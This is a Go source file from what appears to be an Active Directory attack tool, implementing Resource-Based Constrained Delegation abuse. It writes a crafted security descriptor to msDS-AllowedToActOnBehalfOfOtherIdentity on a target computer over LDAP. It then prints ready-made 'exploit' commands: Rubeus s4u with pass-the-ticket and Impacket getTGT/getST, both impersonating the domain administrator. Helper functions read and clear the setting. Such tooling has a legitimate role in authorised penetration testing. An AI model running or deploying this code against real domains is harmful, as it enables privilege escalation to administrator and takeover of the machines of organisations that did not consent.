package ldap

import (
	"encoding/binary"
	"fmt"
	"strings"

	"github.com/go-ldap/ldap/v3"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// SetRBCD configures Resource-Based Constrained Delegation
// Allows controlledAccount to delegate to targetComputer
func SetRBCD(targetComputer, controlledAccount string) error {
	output.PrintHeader("Set RBCD Configuration")
	output.PrintInfo("Target: %s", targetComputer)
	output.PrintInfo("Controlled Account: %s", controlledAccount)

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Normalize computer names (remove $ if present)
	targetSearch := strings.TrimSuffix(targetComputer, "$")
	controlledSearch := strings.TrimSuffix(controlledAccount, "$")

	// Find target computer
	targetFilter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", targetSearch)
	targetResult, err := ctx.Search(targetFilter, []string{"distinguishedName", "samAccountName"}, "")
	if err != nil || len(targetResult.Entries) == 0 {
		// Try without $ suffix
		targetFilter = fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s))", targetSearch)
		targetResult, err = ctx.Search(targetFilter, []string{"distinguishedName", "samAccountName"}, "")
		if err != nil || len(targetResult.Entries) == 0 {
			return fmt.Errorf("target computer not found: %s", targetComputer)
		}
	}

	targetDN := targetResult.Entries[0].DN
	output.PrintSuccess("Found target: %s", targetDN)

	// Find controlled account (can be computer or user)
	controlledFilter := fmt.Sprintf("(samAccountName=%s$)", controlledSearch)
	controlledResult, err := ctx.Search(controlledFilter, []string{"objectSid", "samAccountName"}, "")
	if err != nil || len(controlledResult.Entries) == 0 {
		// Try without $ suffix
		controlledFilter = fmt.Sprintf("(samAccountName=%s)", controlledSearch)
		controlledResult, err = ctx.Search(controlledFilter, []string{"objectSid", "samAccountName"}, "")
		if err != nil || len(controlledResult.Entries) == 0 {
			return fmt.Errorf("controlled account not found: %s", controlledAccount)
		}
	}

	sidBytes := controlledResult.Entries[0].GetRawAttributeValue("objectSid")
	sidStr := formatSID(sidBytes)
	output.PrintSuccess("Found controlled account SID: %s", sidStr)

	// Build security descriptor
	// Format: https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-dtyp/7d4dac05-9cef-4563-a058-f108abecce1d
	sd := buildSecurityDescriptor(sidBytes)

	output.PrintVerbose("Security descriptor built (%d bytes)", len(sd))

	// Set msDS-AllowedToActOnBehalfOfOtherIdentity
	modReq := ldap.NewModifyRequest(targetDN, nil)
	modReq.Replace("msDS-AllowedToActOnBehalfOfOtherIdentity", []string{string(sd)})

	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to set RBCD: %w", err)
	}

	output.PrintSuccess("RBCD configured successfully!")
	output.PrintSuccess("%s can now delegate to %s", controlledAccount, targetComputer)

	// Show next steps
	showRBCDNextSteps(controlledAccount, targetComputer, ctx.Domain, ctx.DomainController)

	return nil
}

// GetRBCD retrieves and displays RBCD configuration for a computer
func GetRBCD(targetComputer string) error {
	output.PrintHeader("Get RBCD Configuration")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	targetSearch := strings.TrimSuffix(targetComputer, "$")

	// Find target computer
	filter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", targetSearch)
	attributes := []string{
		"distinguishedName",
		"samAccountName",
		"dNSHostName",
		"msDS-AllowedToActOnBehalfOfOtherIdentity",
	}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil || len(result.Entries) == 0 {
		// Try without $ suffix
		filter = fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s))", targetSearch)
		result, err = ctx.Search(filter, attributes, "")
		if err != nil || len(result.Entries) == 0 {
			return fmt.Errorf("computer not found: %s", targetComputer)
		}
	}

	entry := result.Entries[0]
	// AD returns these as "sAMAccountName"/"dNSHostName"; GetAttributeValue is
	// case-sensitive (exact match), so use the case-insensitive getter.
	samName := entry.GetEqualFoldAttributeValue("sAMAccountName")
	dnsName := entry.GetEqualFoldAttributeValue("dNSHostName")

	output.PrintSuccess("Computer: %s", samName)
	output.PrintInfo("DNS Name: %s", dnsName)

	// Check for RBCD configuration
	rbcdBytes := entry.GetRawAttributeValue("msDS-AllowedToActOnBehalfOfOtherIdentity")
	if len(rbcdBytes) == 0 {
		output.PrintWarning("No RBCD configuration found")
		output.PrintInfo("msDS-AllowedToActOnBehalfOfOtherIdentity is empty")
		return nil
	}

	// Parse security descriptor
	parseSecurityDescriptor(rbcdBytes, ctx)

	return nil
}

// ClearRBCD removes RBCD configuration from a computer
func ClearRBCD(targetComputer string, force bool) error {
	output.PrintHeader("Clear RBCD Configuration")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	targetSearch := strings.TrimSuffix(targetComputer, "$")

	// Find target computer
	filter := fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s$))", targetSearch)
	attributes := []string{"distinguishedName", "msDS-AllowedToActOnBehalfOfOtherIdentity"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil || len(result.Entries) == 0 {
		filter = fmt.Sprintf("(&(objectClass=computer)(samAccountName=%s))", targetSearch)
		result, err = ctx.Search(filter, attributes, "")
		if err != nil || len(result.Entries) == 0 {
			return fmt.Errorf("computer not found: %s", targetComputer)
		}
	}

	entry := result.Entries[0]
	targetDN := entry.DN

	// Check if RBCD is configured
	rbcdBytes := entry.GetRawAttributeValue("msDS-AllowedToActOnBehalfOfOtherIdentity")
	if len(rbcdBytes) == 0 {
		output.PrintInfo("No RBCD configuration found on %s", targetComputer)
		return nil
	}

	// Show current config
	output.PrintInfo("Current RBCD configuration:")
	parseSecurityDescriptor(rbcdBytes, ctx)

	if !force {
		output.PrintWarning("Use --force flag to confirm clearing RBCD")
		return fmt.Errorf("operation cancelled (use --force to confirm)")
	}

	// Clear the attribute
	modReq := ldap.NewModifyRequest(targetDN, nil)
	modReq.Replace("msDS-AllowedToActOnBehalfOfOtherIdentity", []string{})

	if err := ctx.Conn.Modify(modReq); err != nil {
		return fmt.Errorf("failed to clear RBCD: %w", err)
	}

	output.PrintSuccess("RBCD cleared from %s", targetComputer)
	return nil
}

// Helper functions

// buildSecurityDescriptor creates a security descriptor for RBCD
// Format: SECURITY_DESCRIPTOR structure (MS-DTYP 2.4.6)
func buildSecurityDescriptor(ownerSID []byte) []byte {
	// Security Descriptor structure:
	// Revision (1 byte): 0x01
	// Sbz1 (1 byte): 0x00
	// Control (2 bytes): 0x8004 (SE_DACL_PRESENT | SE_SELF_RELATIVE)
	// OffsetOwner (4 bytes)
	// OffsetGroup (4 bytes)
	// OffsetSacl (4 bytes): 0x00000000
	// OffsetDacl (4 bytes)

	sidLen := len(ownerSID)

	// ACL structure:
	// AclRevision (1 byte): 0x02
	// Sbz1 (1 byte): 0x00
	// AclSize (2 bytes)
	// AceCount (2 bytes): 0x0001
	// Sbz2 (2 bytes): 0x0000

	// ACE structure (ACCESS_ALLOWED_ACE):
	// AceType (1 byte): 0x00 (ACCESS_ALLOWED_ACE_TYPE)
	// AceFlags (1 byte): 0x00
	// AceSize (2 bytes)
	// AccessMask (4 bytes): 0x10000000 (GENERIC_ALL)
	// SID

	aceSize := 8 + sidLen  // Header (8 bytes) + SID
	aclSize := 8 + aceSize // ACL header (8 bytes) + ACE

	// Calculate offsets
	headerSize := 20
	offsetOwner := uint32(headerSize)
	offsetGroup := uint32(headerSize + sidLen)
	offsetDacl := uint32(headerSize + sidLen + sidLen)

	totalSize := headerSize + sidLen + sidLen + aclSize

	sd := make([]byte, totalSize)

	// Security Descriptor header
	sd[0] = 0x01                                   // Revision
	sd[1] = 0x00                                   // Sbz1
	binary.LittleEndian.PutUint16(sd[2:4], 0x8004) // Control
	binary.LittleEndian.PutUint32(sd[4:8], offsetOwner)
	binary.LittleEndian.PutUint32(sd[8:12], offsetGroup)
	binary.LittleEndian.PutUint32(sd[12:16], 0) // OffsetSacl (null)
	binary.LittleEndian.PutUint32(sd[16:20], offsetDacl)

	// Owner SID
	copy(sd[offsetOwner:], ownerSID)

	// Group SID (same as owner)
	copy(sd[offsetGroup:], ownerSID)

	// DACL
	daclOffset := int(offsetDacl)
	sd[daclOffset] = 0x02                                             // AclRevision
	sd[daclOffset+1] = 0x00                                           // Sbz1
	binary.LittleEndian.PutUint16(sd[daclOffset+2:], uint16(aclSize)) // AclSize
	binary.LittleEndian.PutUint16(sd[daclOffset+4:], 1)               // AceCount
	binary.LittleEndian.PutUint16(sd[daclOffset+6:], 0)               // Sbz2

	// ACE
	aceOffset := daclOffset + 8
	sd[aceOffset] = 0x00                                             // AceType (ACCESS_ALLOWED)
	sd[aceOffset+1] = 0x00                                           // AceFlags
	binary.LittleEndian.PutUint16(sd[aceOffset+2:], uint16(aceSize)) // AceSize
	binary.LittleEndian.PutUint32(sd[aceOffset+4:], 0x10000000)      // AccessMask (GENERIC_ALL)
	copy(sd[aceOffset+8:], ownerSID)                                 // SID

	return sd
}

// parseSecurityDescriptor parses and displays RBCD security descriptor
func parseSecurityDescriptor(sdBytes []byte, ctx *auth.Context) {
	if len(sdBytes) < 20 {
		output.PrintError("Invalid security descriptor (too short)")
		return
	}

	// Read offsets
	offsetDacl := binary.LittleEndian.Uint32(sdBytes[16:20])

	if offsetDacl == 0 || int(offsetDacl) >= len(sdBytes) {
		output.PrintWarning("No DACL present")
		return
	}

	output.PrintSuccess("Accounts allowed to delegate TO this computer:")

	// Parse DACL
	daclOffset := int(offsetDacl)
	if daclOffset+8 > len(sdBytes) {
		output.PrintError("Invalid DACL offset")
		return
	}

	aceCount := binary.LittleEndian.Uint16(sdBytes[daclOffset+4 : daclOffset+6])

	if aceCount == 0 {
		output.PrintInfo("(empty DACL)")
		return
	}

	// Parse ACEs
	aceOffset := daclOffset + 8
	for i := 0; i < int(aceCount); i++ {
		if aceOffset+8 > len(sdBytes) {
			break
		}

		aceSize := binary.LittleEndian.Uint16(sdBytes[aceOffset+2 : aceOffset+4])
		accessMask := binary.LittleEndian.Uint32(sdBytes[aceOffset+4 : aceOffset+8])

		// Extract SID (starts at offset 8 in ACE)
		sidStart := aceOffset + 8
		sidEnd := aceOffset + int(aceSize)
		if sidEnd > len(sdBytes) {
			break
		}

		sidBytes := sdBytes[sidStart:sidEnd]
		sidStr := formatSID(sidBytes)

		// Try to resolve SID to account name
		accountName := resolveSIDToName(sidStr, ctx)

		output.PrintWarning("  %s", accountName)
		output.PrintVerbose("    SID: %s", sidStr)
		output.PrintVerbose("    Access: 0x%08X", accessMask)

		aceOffset += int(aceSize)
	}
}

// formatSID converts binary SID to string format
// formatSID is the internal alias for the package-public FormatSID — kept so
// existing call sites in this package don't have to change.
func formatSID(sidBytes []byte) string { return FormatSID(sidBytes) }

// resolveSIDToName attempts to resolve a SID to an account name
func resolveSIDToName(sidStr string, ctx *auth.Context) string {
	// Try to find account by SID
	filter := fmt.Sprintf("(objectSid=%s)", sidStr)
	result, err := ctx.Search(filter, []string{"sAMAccountName"}, "")
	if err == nil && len(result.Entries) > 0 {
		if name := result.Entries[0].GetEqualFoldAttributeValue("sAMAccountName"); name != "" {
			return name
		}
	}

	// Fall back to the raw SID so the ACE is never displayed blank.
	return sidStr
}

// showRBCDNextSteps displays instructions for using the RBCD configuration
func showRBCDNextSteps(controlledAccount, targetComputer, domain, dc string) {
	output.PrintHeader("Next Steps")

	targetFqdn := strings.TrimSuffix(targetComputer, "$")
	if !strings.Contains(targetFqdn, ".") && domain != "" {
		targetFqdn = fmt.Sprintf("%s.%s", targetFqdn, domain)
	}

	dcParam := ""
	if dc != "" {
		dcParam = fmt.Sprintf(" /dc:%s", dc)
	}

	fmt.Println("Use Rubeus or Impacket to exploit:")
	fmt.Println()
	fmt.Println("Option 1: Rubeus (Windows)")
	fmt.Printf("  # Get hash\n")
	fmt.Printf("  Rubeus.exe hash /password:<password> /user:%s /domain:%s\n", controlledAccount, domain)
	fmt.Printf("  \n")
	fmt.Printf("  # S4U attack\n")
	fmt.Printf("  Rubeus.exe s4u /user:%s /rc4:<hash> /impersonateuser:administrator /msdsspn:cifs/%s /domain:%s%s /ptt\n",
		controlledAccount, targetFqdn, domain, dcParam)
	fmt.Println()
	fmt.Println("Option 2: Impacket (Linux)")
	fmt.Printf("  # Get TGT\n")
	fmt.Printf("  getTGT.py %s/%s:<password>\n", domain, controlledAccount)
	fmt.Printf("  \n")
	fmt.Printf("  # S4U2self + S4U2proxy\n")
	fmt.Printf("  getST.py -spn cifs/%s -impersonate administrator %s/%s -k -no-pass\n",
		targetFqdn, domain, controlledAccount)
	fmt.Println()
	output.PrintWarning("Remember: RBCD requires the controlled account to have a password/key")
}
